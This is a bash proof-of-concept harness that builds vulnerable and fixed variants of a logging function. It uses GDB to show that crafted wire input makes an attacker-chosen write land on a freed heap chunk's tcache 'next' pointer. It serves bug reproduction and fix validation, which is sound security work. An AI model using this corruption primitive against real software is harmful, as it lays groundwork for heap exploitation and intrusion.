#!/bin/bash
# Reproducible heap-adjacency probe: aligned wire input drives the pinned sink
# so the attacker-chosen string write starts exactly at the freed neighbour
# chunk's tcache `next` word (log_buffer+528). Builds probe binaries from the
# pinned extracted function bodies, records GDB readback for vulnerable and
# fixed arms, and runs a safe-input control. Never contacts a non-loopback host.
set -uo pipefail
cd "$(dirname "$0")/.."
GEN=harness/gen
LOG=harness/evidence
mkdir -p "$LOG"

for arm in vuln fixed; do
  { echo '#include "shim.h"'; cat "$GEN/fn.$arm.cpp" "$GEN/process.$arm.cpp" \
    harness/main_wire_probe.cpp; } > "$GEN/main_wire_probe.$arm.cpp"
  g++ -std=gnu++17 -O0 -g -fno-omit-frame-pointer -DUSE_SHIM_LOOPBACK_UDP \
      -I harness "$GEN/main_wire_probe.$arm.cpp" \
      -o "$GEN/dgr.probe.$arm.wire.plain" || exit 2
done

pass=0
fail=0
check() {
  local name="$1" file="$2" pattern="$3"
  if grep -qF "$pattern" "$LOG/$file"; then
    echo "PASS $name"; pass=$((pass + 1))
  else
    echo "FAIL $name expected=$pattern"; fail=$((fail + 1))
  fi
}

for arm in vuln fixed; do
  {
    echo "=== $arm probe 67/1/short=1/slen=8 ==="
    timeout 30 gdb -q -batch \
      -ex 'set pagination off' \
      -ex "break main_wire_probe.$arm.cpp:177 if item == 193" \
      -ex 'run 67 1 1 8' \
      -ex 'printf "log_buffer=%p log_ptr=%p offset=%ld remaining=%d len=%d item=%u\n", log_buffer, log_ptr, log_ptr-log_buffer, log_remaining, log_length, item' \
      -ex 'x/4gx log_buffer+512' \
      -ex 'x/24bx log_buffer+528' \
      -ex 'printf "adjacent_chunk_user=%p next_word=%p\n", log_buffer+528, *(void **)(log_buffer+528)' \
      -ex 'continue' -ex 'kill' \
      --args "$GEN/dgr.probe.$arm.wire.plain" 67 1 1 8
  } > "$LOG/gdb-tcache-adjacency-$arm-n67.txt" 2>&1
  check "tcache-adjacency-$arm" "gdb-tcache-adjacency-$arm-n67.txt" 'next_word=0x4'
done

"$GEN/dgr.probe.vuln.wire.plain" 1 1 0 8 > "$LOG/tcache-safe-control.txt" 2>&1
check 'tcache-safe-control' tcache-safe-control.txt 'DGR_WIRE_DONE log_calls=2 log_len=78'

echo "ADJACENCY_OK $pass PASS / $fail FAIL"
[ "$fail" -eq 0 ]
